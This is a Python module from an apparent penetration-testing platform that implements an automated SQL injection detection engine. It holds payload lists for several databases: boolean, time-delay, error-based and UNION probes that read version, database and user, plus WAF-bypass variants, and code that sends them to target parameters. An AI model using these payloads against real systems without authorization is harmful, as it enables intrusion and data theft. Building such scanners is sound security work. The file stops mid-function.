# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/web_injection_engines.py
"""web_injection_engines —— 由 web_engines.py（web_engines）按漏洞家族拆分而来（2026-09-30）。

原模块保留为 re-export 兼容壳；fixture 的 `module:` 字段已同步指向本模块。
"""

import re
import asyncio
import time
from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.utils import (
    build_attack_url, async_get, is_timeout_result,
)
from vulnclaw.engines.base import BaseEngine, _parse_response, is_server_output
from vulnclaw.engines.base import classify_payload_family, WafBlockTracker
from vulnclaw.core.stats import welch_significant, mean_of
from typing import Dict, List, Optional, Tuple


from .web_engines_shared import (
    _WAF_BLOCK_BAIL,
)

# P1-15b：同参数连续"不稳定响应"（0/429/5xx，含被反制封禁判定为 status 0）
# 达到该次数即停止后续 payload——目标不合作时继续全量检测只是空转。
_UNSTABLE_BAIL = 2


# P1-15b：DB 指纹探测连续多少次"响应与基线无相似"就提前放弃（目标不合作）
_FINGERPRINT_UNHELPFUL_BAIL = 3


# 2026-10-21 修（引擎在预算内自收口并返回部分结果）
# ----------------------------------------------------
# 编排层（phases_executor._execute_engine_check）给每个引擎套 engine_task_timeout_s
# （默认 90s）的 asyncio.wait_for，超时即**整份结果丢弃**（已确认的 finding 也没了）。
# 本模块的三个注入引擎（SQLi / CMDI / NoSQL）统一按下面这套口径自收口：
#   1) deadline 来自编排层 kwargs（缺失时自给 engine_task_timeout_s）；
#   2) 每个 HTTP 请求的 timeout = min(base_timeout, max(1.0, 剩余预算))；
#   3) 预算耗尽时**保留已确认的 finding** 并返回，不整份丢弃；
#   4) 前期成本阶段（参数探针 / DB 指纹）在预算不足时跳过 —— 它们本身不产生判定
#      结论（probe_param 恒 True；指纹失败只降级为 "All"），跳过不改变判据，只省请求。
_BUDGET_RESERVE_S = 3.0
_BUDGET_MIN_TIMEOUT_S = 1.0
# 最低可行预算：剩余预算低于此值时，最多只够跑 1~2 次请求（引擎每次请求的
# 自身 CPU 开销约 10~30ms），主循环的确认点几乎必然落在 deadline 之后 ⇒
# 继续发请求只是空转，且外层 wait_for 会把整轮砍掉 ⇒ 入口直接返回。
_BUDGET_MIN_VIABLE_S = 0.5
# 带外盲注的最低预算：剩余预算低于此值时连一次回环等待都跑不完，直接放弃。
_BUDGET_MIN_OOB_S = 8.0
# 单轮带外回环等待上限（秒），避免抢掉外层 wait_for 的时间片。
_OOB_MAX_WAIT_S = 12
# 2026-10-21（capgap）：带外回环要占用的**请求额度**（从带内 max_payloads 里预留，
#   不是额外追加）。此前带外在带内 8 发之外再加 4 发，负例端点实测 12 发，突破
#   tests/test_engines_core.py 的「负例请求 <= 10」预算护栏 —— 带外是判定手段
#   而不是额外特权，必须与带内共用同一份请求预算。
_OOB_RESERVE_SLOTS = 2
# 带内探针的最低保留额度：额度小到连带内都跑不起来时，宁可不做带外。
_BUDGET_MIN_INBAND = 2


def _resolve_deadline(kwargs) -> float:
    """本轮墙钟截止（time.monotonic 绝对时刻）。

    编排层把 deadline 灌进 kwargs；缺失时自给 settings.engine_task_timeout_s
    （脱离编排器单跑时也必须有界）。
    """
    _dl = (kwargs or {}).get('deadline')
    if _dl is None:
        return time.monotonic() + float(settings.engine_task_timeout_s or 90)
    try:
        return float(_dl)
    except (TypeError, ValueError):
        return time.monotonic() + float(settings.engine_task_timeout_s or 90)


def _budget_remaining(deadline: Optional[float]) -> float:
    """剩余预算（秒）。<=0 表示已无预算，调用方必须立即收口。"""
    if deadline is None:
        return float('inf')
    try:
        return float(deadline) - time.monotonic()
    except (TypeError, ValueError):
        return 0.0


def _converge_timeout(base_timeout, budget_left: float) -> float:
    """按剩余预算收敛单请求超时：min(base_timeout, max(1.0, 剩余预算))。

    这是本次修复的核心 —— 让引擎在 deadline 附近迅速收口返回，
    而不是挂在一条 30s 长请求上直到被外层 wait_for 砍掉整份结果。
    """
    try:
        base = float(base_timeout)
    except (TypeError, ValueError):
        base = 10.0
    try:
        left = float(budget_left)
    except (TypeError, ValueError):
        left = 0.0
    return min(base, max(_BUDGET_MIN_TIMEOUT_S, left))


# 2026-11-08（D1）：快失败探针选取 —— 独立成模块级纯函数，可被测试直接断言。
# 缺陷原状：时间探针"找到第一条就 break" ⇒ 恒为 payloads 里第一条时间形态（MSSQL 的
#   堆叠 WAITFOR）；MySQL/PostgreSQL 目标不认它，立刻返回 ⇒ 拿不到延时信号。布尔对
#   "见到 1=2 就 break" ⇒ 而 payloads[:2] 本身就是 OR 真/假 对 ⇒ AND 族一条都收不进来；
#   被 WAF 拦 " or " 的目标上 OR 族直接 403 ⇒ 快失败在任何布尔形态上都拿不到信号 ⇒
#   下方 `if not _any_signal: return None` ⇒ 全量检测（含 A/B 复核）永不执行。
# 实测 hard_lab /time_blind（只认 sleep/benchmark）：旧探针集 0/4 命中（0.47~0.51s），
#   把 `1 AND SLEEP(5)` 挪进探针集后 2/2 命中（8.49s / 8.52s）——判据 `_probe_elapsed >= 1.5`
#   无罪，坏的是"发给目标的是哪一种方言"。
_TIME_PROBE_KEYS = ('SLEEP(', 'PG_SLEEP(', 'WAITFOR DELAY', 'DBMS_LOCK.SLEEP')
# 已识别数据库 → 优先方言。字典里没有的库（含 'All'）走双向兜底。
_DB_TIME_PREF = {
    'MySQL': ('SLEEP(',),
    'PostgreSQL': ('PG_SLEEP(',),
    'Oracle': ('DBMS_LOCK.SLEEP',),
    'SQL Server': ('WAITFOR DELAY',),
}
_FALLBACK_TIME_PREF = ('SLEEP(', 'WAITFOR DELAY')
# 布尔族：OR / AND 各保真、假一对。OR 族优先（payloads[:2] 已含），
# AND 族补齐 —— 拦 " or " 的 WAF 上 OR 族必 403，只有 AND 能落地。
_BOOL_PAIRS = (
    (' OR 1=1', ' OR 1=2'),
    ('AND 1=1', 'AND 1=2'),
    ('AND 1=2', 'AND 1=1'),
    ('1=1', '1=2'),
)
# 探针总数上限：快失败是"要不要进全量"的优化，本身不能变成一次全量扫描。
_FAST_FAIL_MAX_PROBES = 6


def select_fast_fail_probes(
    payloads: List[Tuple[str, str]],
    db_type: str = 'All',
    limit: int = _FAST_FAIL_MAX_PROBES,
) -> List[Tuple[str, str]]:
    """按方言优先级挑选快失败探针（纯函数，无 IO，可单测）。

    顺序：payloads 前两条（通常是 OR 布尔对）→ 本库方言的延时探针最多 2 条
    （排除 `SLEEP(0)` / `0:0:0` 这类对照形态：白花一次请求拿不到延时信号）
    → OR / AND 各保真、假一对。去重后截断到 `limit`。
    """
    payloads = list(payloads or [])
    probes: List[Tuple[str, str]] = list(payloads[:2])

    pref = _DB_TIME_PREF.get(db_type) or _FALLBACK_TIME_PREF
    time_probes: List[Tuple[str, str]] = []
    for _p, _d in payloads:
        _up = str(_p).upper()
        if not any(k in _up for k in _TIME_PROBE_KEYS):
            continue
        if 'SLEEP(0)' in _up or '0:0:0' in str(_p):
            continue
        if (_p, _d) not in time_probes:
            time_probes.append((_p, _d))
    # 稳定排序：本库方言在前，其余按原始顺序兜底（不认方言的目标也不能一条都不发）
    time_probes.sort(
        key=lambda pd: 0 if any(k in str(pd[0]).upper() for k in pref) else 1
    )
    for tp in time_probes[:2]:
        if tp not in probes:
            probes.append(tp)

    for true_mark, false_mark in _BOOL_PAIRS:
        t = f = None
        for _p, _d in payloads:
            _up = str(_p).upper()
            if t is None and true_mark in _up:
                t = (_p, _d)
            if f is None and false_mark in _up:
                f = (_p, _d)
            if t is not None and f is not None:
                break
        for cand in (t, f):
            if cand and cand not in probes:
                probes.append(cand)

    return probes[:max(1, int(limit or _FAST_FAIL_MAX_PROBES))]

# ============================================================
# SQLiEngine（修复：指纹缓存 + 时间盲注基线）
# ============================================================
class SQLiEngine(BaseEngine):
    """SQL注入检测引擎 - 修复版 v3.1"""

    name = "sqli"
    description = "SQL注入检测引擎 (修复版)"

    priority_params = ["id", "user", "uid", "page", "sort", "order", "cat",
                       "cid", "product", "item", "post", "news", "article",
                       "query", "search", "filter", "where", "group", "by",
                       "having", "limit", "offset", "name", "email"]

    FINGERPRINT_CACHE_TTL = 300
    NORMAL_RESP_REFRESH_INTERVAL = 60
    SQL_PARAM_BLACKLIST = ("nreum", "newrelic")
    # 高辨识度 SQL 报错短语；仅这些才判为报错，避免把页面里 "SQL Injection" 链接、
    # 数据库名提及等静态内容误判（曾导致 DVWA 首页刷 11 条报错注入误报）。
    SQL_ERROR_PHRASES = (
        "you have an error in your sql syntax",
        "sql syntax error",
        "unclosed quotation mark",
        "microsoft ole db provider",
        "ole db provider for odbc",
        "sqlstate",
        "ora-",
        "sqlcode",
        "mysql_fetch",
        "mysqli_query",
        "mysqli_fetch",
        "pg_query",
        "psql: error",
        "warning: mysql",
        "native error",
        "invalid query",
        "mysql server has gone away",
        "odbc driver",
        "db2 sql error",
        # SQLite / 通用报错特征（Python/PHP/Node 应用大量使用 SQLite，原短语表漏覆盖）
        "sqlite error",
        "sqlite3.operationalerror",
        "sqlite_exception",
        "near \"",
        "unterminated string literal",
        "syntax error near",
        "ambiguous column",
    )

    def __init__(self):
        super().__init__()
        self._fingerprint_cache: Dict[str, Tuple[str, float]] = {}
        self._cache_lock = asyncio.Lock()
        self._normal_resp_cache: Dict[str, Tuple[Tuple[int, str, Dict], float]] = {}
        self._normal_resp_lock = asyncio.Lock()
        logger.info(f"🔍 SQLi 指纹缓存 TTL: {self.FINGERPRINT_CACHE_TTL}s, 基线刷新间隔: {self.NORMAL_RESP_REFRESH_INTERVAL}s")

    DATABASE_FINGERPRINTS = {
        "MySQL": {"version": "SELECT @@version", "database": "SELECT database()", "user": "SELECT user()", "concat": "CONCAT", "comment": "-- ", "stacked": True},
        "PostgreSQL": {"version": "SELECT version()", "database": "SELECT current_database()", "user": "SELECT current_user", "concat": "||", "comment": "-- ", "stacked": True},
        "Oracle": {"version": "SELECT banner FROM v$version", "database": "SELECT sys_context('userenv','db_name') FROM dual", "user": "SELECT user FROM dual", "concat": "||", "comment": "--", "stacked": False},
        "SQL Server": {"version": "SELECT @@version", "database": "SELECT DB_NAME()", "user": "SELECT SYSTEM_USER", "concat": "+", "comment": "--", "stacked": True},
        "SQLite": {"version": "SELECT sqlite_version()", "database": "SELECT file", "user": "SELECT 'sqlite'", "concat": "||", "comment": "--", "stacked": False}
    }

    COMMON_PAYLOADS = [
        # ========================================================
        # 2026-11-08 修（数值型注入漏报）—— 顺序即优先级：
        # `_get_payloads_for_db` 末尾是 `unique[:max_count]`，而
        # `self.max_payloads = 20` ⇒ **列表尾部会被直接截掉**，
        # 于是"放进去"≠"会被发出去"。所以数值型形态必须占头部。
        # ========================================================
        # 原表全是"引号闭合型"（1' AND 1=1 / 1'1 …）。对**数值型**参数
        # （?id=1 直接拼进 SQL）引号会让语句报错、响应被吞成空 body
        # （实测 /ReadNews.aspx?id=1 返回 200 但 len=0）⇒ 无差分无回显，
        # 布尔判据全部落空。
        # ⚠️ 另一处坑：`build_attack_url` 是**替换**参数值而不是追加，
        # 所以 payload 必须自带前导数字（`1 OR 1=1`），
        # 写成 `OR 1=1` 会被拼成 `id=OR+1%3D1` → 参数失效 → len=0。
        # 实测（id=1 基线 13528B / id=2 基线 30614B）：
        #   id=1 OR 1=1   → 22936   id=1 OR 1=2  → 13528   ← 差分成立
        #   id=2 AND 1=1  → 30644   id=2 AND 1=2 → 13534   ← 差分成立
        #   id=1 AND 1=1  → 13534   （与基线同长，此对在本目标无差分）
        ("1 OR 1=1", "数值布尔真(OR,基线上)"),
        ("1 OR 1=2", "数值布尔假(OR,基线上)"),
        ("2 AND 1=1", "数值布尔真(AND,基线上)"),
        ("2 AND 1=2", "数值布尔假(AND,基线上)"),
        ("1 AND 1=1", "数值布尔真(AND,基线下)"),
        ("1 AND 1=2", "数值布尔假(AND,基线下)"),
        # 数值参数的堆叠时间注入：引号形态 `1' WAITFOR DELAY '0:0:5'--`
        # 在数值参数上直接报错（body 为空），分号堆叠形态实测 +5.3s 稳定复现
        # （5495~5651ms vs 对照 865ms）。
        ("1;WAITFOR DELAY '0:0:5'--", "MSSQL堆叠时间(数值参数)"),
        ("1;WAITFOR DELAY '0:0:0'--", "MSSQL堆叠时间对照"),
        ("1 AND SLEEP(5)", "MySQL时间盲注(数值参数)"),
        ("1 AND SLEEP(0)", "MySQL时间盲注对照(数值参数)"),
        # ---- 以下为引号闭合型（字符串型参数用），保持在 20 条截断线内 ----
        # 无特征布尔对（WAF 绕过，线2.1）：不含 union/--/*/#/' or '
        ("1'1", "数字自逆布尔"),
        ("1'2", "数字自逆布尔对比"),
        ("1'OR 1=1", "无空格OR布尔"),
        ("1'OR 1=2", "无空格OR布尔对比"),
        ("1' AND SLEEP(5)", "时间盲注-无注释"),
        ("' OR '1'='1", "经典布尔绕过"),
        ("1' AND '1'='1", "闭合绕过"),
        ("1' AND '1'='2", "布尔对比"),
        ("'", "单引号探测"),
        ('"', "双引号探测"),
    ]

    MYSQL_PAYLOADS = [
        ("1' AND SLEEP(5)", "时间盲注-无注释"),
        ("1' AND SLEEP(5)--", "MySQL时间盲注(5s)"),
        ("' OR SLEEP(5)#", "MySQL时间盲注变体"),
        ("1' AND extractvalue(1,concat(0x7e,version()))--", "MySQL报错注入"),
        ("1' AND updatexml(1,concat(0x7e,version()),1)--", "MySQL报错注入"),
        ("1' UNION SELECT NULL--", "UNION探测列数"),
        ("1' UNION SELECT NULL,NULL--", "UNION两列"),
        ("1' UNION SELECT NULL,NULL,NULL--", "UNION三列"),
        ("1' UNION SELECT NULL,NULL,NULL,NULL--", "UNION四列"),
        ("1' UNION SELECT @@version--", "UNION获取版本"),
        ("1' UNION SELECT database()--", "UNION获取数据库"),
        ("1' UNION SELECT user()--", "UNION获取用户"),
        ("1'/**/OR/**/'1'='1", "注释绕过"),
        ("1'%0AOR%0A'1'='1", "换行绕过"),
        ("1'||'1'='1", "字符串拼接"),
    ]

    POSTGRESQL_PAYLOADS = [
        ("1' AND pg_sleep(5)--", "PostgreSQL时间盲注"),
        ("1' AND 1=CAST(version() AS int)--", "PostgreSQL报错"),
        ("1' UNION SELECT NULL,version()--", "UNION版本"),
        ("1' UNION SELECT NULL,current_database()--", "UNION数据库"),
    ]

    ORACLE_PAYLOADS = [
        ("1' AND DBMS_LOCK.SLEEP(5)--", "Oracle时间盲注"),
        ("1' AND 1=dbms_pipe.receive_message('R',5)--", "Oracle时间盲注"),
        ("1' UNION SELECT NULL,version() FROM dual--", "UNION版本"),
        ("1' UNION SELECT NULL,user() FROM dual--", "UNION用户"),
    ]

    MSSQL_PAYLOADS = [
        ("1' WAITFOR DELAY '0:0:5'--", "MSSQL时间盲注"),
        ("1' AND 1=CONVERT(int,@@version)--", "MSSQL报错注入"),
        ("1' UNION SELECT NULL,@@version--", "UNION版本"),
        ("1' UNION SELECT NULL,DB_NAME()--", "UNION数据库"),
    ]

    def _get_payloads_for_db(self, db_type: str, param: str = None, max_count: int = None) -> List[Tuple[str, str]]:
        if max_count is None:
            max_count = self.max_payloads

        all_payloads = self.COMMON_PAYLOADS.copy()

        if db_type == "MySQL":
            all_payloads.extend(self.MYSQL_PAYLOADS)
        elif db_type == "PostgreSQL":
            all_payloads.extend(self.POSTGRESQL_PAYLOADS)
        elif db_type == "Oracle":
            all_payloads.extend(self.ORACLE_PAYLOADS)
        elif db_type == "SQL Server":
            all_payloads.extend(self.MSSQL_PAYLOADS)
        else:
            all_payloads.extend(self.MYSQL_PAYLOADS)
            all_payloads.extend(self.POSTGRESQL_PAYLOADS)
            all_payloads.extend(self.ORACLE_PAYLOADS)
            all_payloads.extend(self.MSSQL_PAYLOADS)

        seen = set()
        unique = []
        for p, d in all_payloads:
            if p not in seen:
                seen.add(p)
                unique.append((p, d))

        if param:
            param_lower = param.lower()
            matched = []
            unmatched = []
            for p, d in unique:
                if param_lower in p.lower() or any(kw in d.lower() for kw in ['id', 'user', 'uid']):
                    matched.append((p, d))
                else:
                    unmatched.append((p, d))
            unique = matched + unmatched

        return unique[:max_count]

    async def _get_fresh_normal_response(self, url: str, session, deadline: Optional[float] = None) -> Optional[Tuple[int, str, Dict]]:
        try:
            resp = await async_get(
                url, session=session,
                timeout=_converge_timeout(10, _budget_remaining(deadline)),
                no_retry=True,
            )
            if isinstance(resp, tuple) and len(resp) >= 2:
                status = resp[0]
                text = resp[1] if resp[1] else ""
                headers = resp[2] if len(resp) > 2 else {}
                if status in (200, 301, 302, 307):
                    return (status, text, headers)
                else:
                    return (200, "", {})
        except Exception as e:  # noqa: BLE001
            logger.debug(f"获取正常响应失败: {e}")
        return None

    async def _get_normal_response(self, url: str, session, force_refresh: bool = False, deadline: Optional[float] = None) -> Tuple[int, str, Dict]:
        async with self._normal_resp_lock:
            now = time.time()
            if url in self._normal_resp_cache and not force_refresh:
                cached_resp, timestamp = self._normal_resp_cache[url]
                if now - timestamp < self.NORMAL_RESP_REFRESH_INTERVAL:
                    return cached_resp

        fresh = await self._get_fresh_normal_response(url, session, deadline=deadline)
        if fresh:
            async with self._normal_resp_lock:
                self._normal_resp_cache[url] = (fresh, time.time())
            return fresh

        return (200, "", {})

    async def _fingerprint_db(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session,
        deadline: Optional[float] = None
    ) -> Tuple[str, bool]:
        """指纹识别数据库类型 - 修复：增加缓存检查"""
        cache_key = f"{url}_{param}"

        async with self._cache_lock:
            if cache_key in self._fingerprint_cache:
                db_type, timestamp = self._fingerprint_cache[cache_key]
                if time.time() - timestamp < self.FINGERPRINT_CACHE_TTL:
                    return db_type, True

        normal = await self._get_normal_response(url, session, deadline=deadline)
        normal_status, normal_text = normal[0], normal[1]
        normal_len = len(normal_text)

        finger_payloads = [
            ("' AND 1=1-- ", ["MySQL", "PostgreSQL", "SQL Server"]),
            ("' AND 1=1-- -", ["PostgreSQL"]),
            ("' AND 1=1#", ["MySQL"]),
            ("' AND 1=1/*", ["Oracle"]),
            ("' AND 1=1--", ["SQL Server"]),
            ("' OR 1=1--", ["MySQL", "PostgreSQL", "SQL Server"]),
        ]

        _unhelpful = 0
        for fp_payload, possible_dbs in finger_payloads:
            # P1-15b：目标不合作（WAF/限流/封禁 → 响应与基线毫无相似）时，
            # 继续跑满 6 个指纹 payload 只是空转放大请求量，连续无信息即停。
            if _unhelpful >= _FINGERPRINT_UNHELPFUL_BAIL:
                logger.debug(f"[{self.name}] 指纹探测连续 {_unhelpful} 次无有效响应，提前终止")
                break
            # 2026-10-21：指纹探测是**前期成本**阶段 —— 预算不足时直接放弃指纹
            # （降级为 "All"，判据不变），不再发请求、也不挂长请求。
            if _budget_remaining(deadline) <= 0:
                logger.debug(f"[{self.name}] 指纹阶段预算耗尽，放弃数据库指纹（降级为 All）")
                break
            try:
                test_url = build_attack_url(url, param, fp_payload, parsed_query)
                resp = await async_get(
                    test_url, session=session,
                    timeout=_converge_timeout(5, _budget_remaining(deadline)),
                    no_retry=True,
                )
                if isinstance(resp, tuple) and len(resp) >= 2:
                    status, text = resp[0], resp[1] if resp[1] else ""
                else:
                    _unhelpful += 1
                    continue

                if status == normal_status and abs(len(text) - normal_len) < 50:
                    error_payloads = {
                        "MySQL": "1' AND extractvalue(1,concat(0x7e,version()))-- ",
                        "PostgreSQL": "1' AND 1=CAST(version() AS int)-- ",
                        "Oracle": "1' AND 1=ctxsys.drithsx.sn(1,version())-- ",
                        "SQL Server": "1' AND 1=CONVERT(int,@@version)-- ",
                    }
                    for db_type, err_payload in error_payloads.items():
                        if db_type not in possible_dbs:
                            continue
                        if _budget_remaining(deadline) <= 0:
                            break
                        err_url = build_attack_url(url, param, err_payload, parsed_query)
                        err_resp = await async_get(
                            err_url, session=session,
                            timeout=_converge_timeout(5, _budget_remaining(deadline)),
                            no_retry=True,
                        )
                        if isinstance(err_resp, tuple) and len(err_resp) >= 2:
                            err_text = err_resp[1] if err_resp[1] else ""
                        else:
                            continue
                        if "SQL" in err_text or "syntax" in err_text or db_type.lower() in err_text.lower():
                            async with self._cache_lock:
                                self._fingerprint_cache[cache_key] = (db_type, time.time())
                            logger.info(f"[{self.name}] 识别数据库: {db_type}")
                            return db_type, True
                else:
                    _unhelpful += 1
            except Exception:  # noqa: BLE001
                logger.debug("suppressed exception (engine audit)")

        logger.debug(f"[{self.name}] 数据库指纹识别失败，返回 Unknown")
        return "Unknown", False

    def _matched_sql_error_phrases(self, text: str):
        """返回响应中命中的报错短语列表（空即无）。仅匹配高辨识度短语。"""
        if not text:
            return []
        tl = text.lower()
        return [p for p in self.SQL_ERROR_PHRASES if p in tl]

    def _has_sql_error(self, text: str) -> bool:
        return bool(self._matched_sql_error_phrases(text))

    def _extract_sql_error(self, text: str) -> str:
        if not text:
            return ""
        patterns = [
            r'SQL syntax.*?([^<"\n]{20,})',
            r'ERROR.*?([^<"\n]{20,})',
            r'Exception.*?([^<"\n]{20,})',
            r'ORA-[0-9]{5}.*?([^<"\n]{20,})',
            r'SQLSTATE.*?([^<"\n]{20,})',
            r'Warning.*?([^<"\n]{20,})',
            r'PostgreSQL.*?ERROR.*?([^<"\n]{20,})',
        ]
        for pattern in patterns:
            match = re.search(pattern, text, re.I)
            if match:
                return match.group(1).strip()[:100]
        lines = text.split('\n')
        for line in lines:
            if any(kw in line.lower() for kw in ['sql', 'error', 'exception', 'warning', 'mysql', 'postgres', 'oracle']):
                return line.strip()[:100]
        return "检测到 SQL 错误特征"

    def _digits_only_diff(self, text_a, text_b) -> bool:
        """线2.1：A/B 仅数字令牌差异检测。

        无特征布尔对在 WAF 过滤下常只差一个数字（"2 rows" vs "0 rows"），
        字符级 difflib(0.15) 对这类差异不敏感（ratio≈0.82 → diff 0.11 < 0.15）。
        若两份响应去数字后的骨架完全一致、且数字令牌集合不同 → 判定布尔差异成立。
        骨架一致约束严格：调用方需先 strip_payload_reflection，否则回显型目标
        （httpbin 类）攻击/逆命题响应仅差回显的 payload 数字，会误判成立。
        """
        if not text_a or not text_b:
            return False
        ta, tb = str(text_a), str(text_b)
        a_digits = set(re.findall(r'\d+', ta))
        b_digits = set(re.findall(r'\d+', tb))
        if not a_digits or not b_digits or a_digits == b_digits:
            return False
        return re.sub(r'\d+', '#', ta) == re.sub(r'\d+', '#', tb)

    def _boolean_reverse_baseline_signature(
        self,
        normal_resp: Tuple[int, str, Dict],
        attack_text: str,
        reverse_text: str,
        payload: str,
        reverse_payload: str,
    ) -> Tuple[bool, str, float, float]:
        """布尔盲注的**语义签名**：真命题偏离基线，逆命题回到基线。

        2026-11-08 新增（ReadNews.aspx?id= 漏报的最后一环）。此前唯一能"确认"
        布尔盲注的路径是 `_digits_only_diff`（要求两侧去数字后骨架完全一致），
        它只覆盖"2 rows vs 0 rows"这类**同构**响应。真实靶场里更常见的是
        **行数不同导致整段 HTML 长度级差异**（实测 `1 OR 1=1` 22936B vs
        `1 OR 1=2` 13528B），骨架必然不同 ⇒ 该判据失效 ⇒ 落到反射验证 ⇒
        盲注本来就没有回显 ⇒ 一律降级"疑似"。**判据缺一条，真洞只能报 Medium 疑似。**

        本判据不是放宽，而是补上语义约束（三条同时成立，任一不满足即不确认）：
        ① 攻击侧显著偏离基线（>=30%）；
        ② 逆命题**回到基线**（<=15%）——这一条是反射/SPA 噪声判不了假的：
           回显型目标的差异随输入线性变化，逆命题不会恰好回到基线；
        ③ 两侧差值的**落差**（attack_diff - reverse_diff >= 20 个百分点），
           排除"两侧都偏离基线但幅度不同"的抖动形态。

        返回 (是否成立, 说明, attack_diff, reverse_diff)。
        """
        try:
            a_diff = 0.0
            r_diff = 0.0
            _a_has, a_diff = self.has_response_diff(
                normal_resp,
                (200, self.strip_payload_reflection(attack_text or "", payload), {}),
                threshold=0.15,
            )
            _r_has, r_diff = self.has_response_diff(
                normal_resp,
                (200, self.strip_payload_reflection(reverse_text or "", reverse_payload), {}),
                threshold=0.15,
            )
        except Exception as e:  # noqa: BLE001
            logger.debug(f"布尔签名判定异常（按不成立处理）: {e}")
            return False, "signature_error", 0.0, 0.0

        if a_diff < 0.30:
            return False, f"攻击侧偏离不足({a_diff:.1%}<30%)", a_diff, r_diff
        if r_diff > 0.15:
            return False, f"逆命题未回基线({r_diff:.1%}>15%)", a_diff, r_diff
        if (a_diff - r_diff) < 0.20:
            return False, f"两侧落差不足({a_diff - r_diff:.1%}<20pp)", a_diff, r_diff
        return True, f"真命题偏离 {a_diff:.1%} / 逆命题回基线 {r_diff:.1%}", a_diff, r_diff

    def _generate_reverse_payload(self, payload: str) -> Optional[str]:
        for pattern, replacement in [
            # 线2.1 WAF 绕过无特征布尔对：精确逆。
            # 必须置于 "1=1"/"1=2" 等泛化 pattern 之前（"1'OR 1=1" 内含 "1=1"）；
            # 数字兜底会把真命题合成真命题（1'1→2'2），故先精确匹配。
            ("1'OR 1=1", "1'OR 1=2"),
            ("1'OR 1=2", "1'OR 1=1"),
            ("1'1", "1'2"),
            ("1'2", "1'1"),
            ("1=1", "1=2"),
            ("1=2", "1=1"),
            ("OR '1'='1", "OR '1'='2"),
            ("OR 1=1", "OR 1=2"),
            ("AND '1'='1", "AND '1'='2"),
            ("AND 1=1", "AND 1=2"),
            ("SLEEP(5)", "SLEEP(0)"),
            ("pg_sleep(5)", "pg_sleep(0)"),
            ("WAITFOR DELAY '0:0:5'", "WAITFOR DELAY '0:0:0'"),
            ("UNION SELECT", "UNION SELECT NULL WHERE 1=2"),
        ]:
            if pattern in payload:
                return payload.replace(pattern, replacement)

        if "'" in payload or '"' in payload:
            digits = re.findall(r'\d+', payload)
            if digits:
                last = digits[-1]
                try:
                    new_val = str(int(last) + 1 if last.isdigit() else 1)
                    return payload.replace(last, new_val, -1)
                except Exception:  # noqa: BLE001
                    logger.debug("suppressed exception (engine audit)")
        # 准确率修复：无法构造"真逆"时返回 None，而不是返回 "'"。
        # 旧版对单引号/双引号探测 payload 返回 "'" 作 B 样本，A/B 变成
        # '"' vs "'" 两种不同语法探测——回显/报错型目标（httpbin）天然不同，
        # 布尔盲注 A/B 验证因此大量假阳性。返回 None 后调用方跳过 A/B，
        # 仅在差异足够大（>30%）时报"疑似"，不再声称"验证通过"。
        return None

    async def _verify_time_based(
        self,
        url: str,
        param: str,
        payload_sleep: str,
        payload_no_sleep: str,
        parsed_query: str,
        session,
        sleep_seconds: int = 5,
        deadline: Optional[float] = None,
    ) -> Tuple[bool, float]:
        """验证时间盲注 —— 2026-09-15 统计化（P2-①）。

        旧逻辑：1 次基线 + 1 次 A/B，阈值 = baseline_rtt + 1.0（手拍）。
        一次 2.7s 的网络尖峰（TLS 握手/代理冷启动）即可越过，把抖动判成注入。

        新逻辑：3 次基线 + 2 次注入 + 2 次对照（无 sleep 的同构 payload），
        用 Welch t 检验（core.stats，双侧 p≈0.02）判断"注入组显著慢于对照"，
        同时要求实用差值下限 max(1.5s, sleep*0.4)——统计显著但幅度无意义
        （如 0.3s 的"显著差异"）不进报告。保留两条旧语义兜底：
        ①注入请求超时而对照正常 → 强信号；②样本不足 → 旧单次判据（fail-safe）。
        """
        # 基线 1 次：只用于 fail-safe 兜底阈值。多次采样必须留给"疑似命中"
        # 的目标 —— 对抗性测试对无效目标的请求数有硬上限（如 500/WAF 页 ≤16），
        # 无差别加采样会把请求预算打爆。
        # 2026-10-20：时间盲注是物理慢的那一段（3×基线 + 2×注入 + 2×对照，单次注入就
        # sleep_seconds 秒）。没有预算就不做 —— 返回 (False, 0.0) 让上层按"非时间型命中"
        # 继续既有判据，而不是把整轮预算耗光后被外层 wait_for 砍掉全部结果。
        _left = _budget_remaining(deadline)
        if deadline is not None and _left <= 0:
            self.log_debug(f"时间盲注验证预算耗尽（{param}），跳过（物理慢段最后做）")
            return False, 0.0
        baseline_start = time.time()
        try:
            await async_get(
                url, session=session,
                timeout=_converge_timeout(3, _budget_remaining(deadline)),
                no_retry=True,
            )
            baseline_rtt = time.time() - baseline_start
        except Exception:  # noqa: BLE001
            baseline_rtt = 0.5
        threshold = baseline_rtt + 1.0

        url_sleep = build_attack_url(url, param, payload_sleep, parsed_query)
        url_no_sleep = build_attack_url(url, param, payload_no_sleep, parsed_query)

        try:
            # ---- 第一轮：单次 A/B 快速判据（旧逻辑，零额外开销）----
            # 无效目标（正常页/500/WAF）在此止步，请求数与改动前一致。
            treatment: List[float] = []
            control: List[float] = []
            t0 = time.time()
            _r_sleep = await async_get(
                url_sleep, session=session,
                timeout=_converge_timeout(sleep_seconds + 5, _budget_remaining(deadline)),
                no_retry=True,
            )
            # 见 docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md —— 超时是**返回值** status=0 而非异常，故必须显式判定（改前的 `except asyncio.TimeoutError` 恒不可达）。此处保留原「截断观测：超时≈很慢」语义。
            treatment.append(
                float(sleep_seconds + 4) if is_timeout_result(_r_sleep) else time.time() - t0
            )
            t0 = time.time()
            _r_nosleep = await async_get(
                url_no_sleep, session=session,
                timeout=_converge_timeout(10, _budget_remaining(deadline)),
                no_retry=True,
            )
            control.append(10.0 if is_timeout_result(_r_nosleep) else time.time() - t0)

            quick_diff = mean_of(treatment) - mean_of(control)
            if quick_diff <= threshold:
                return False, quick_diff  # 快速排除：不做统计采样

            # ---- 第二轮：疑似命中 → 补 1 组样本做 Welch 检验 ----
            # 单次网络尖峰（TLS 握手/代理冷启动）能越过快速判据，但撑不过统计检验。
            t0 = time.time()
            _r_sleep2 = await async_get(
                url_sleep, session=session,
                timeout=_converge_timeout(sleep_seconds + 5, _budget_remaining(deadline)),
                no_retry=True,
            )
            # 同第一轮：超时是返回值，显式判定（原 `except asyncio.TimeoutError` 恒不可达）。
            treatment.append(
                float(sleep_seconds + 4) if is_timeout_result(_r_sleep2) else time.time() - t0
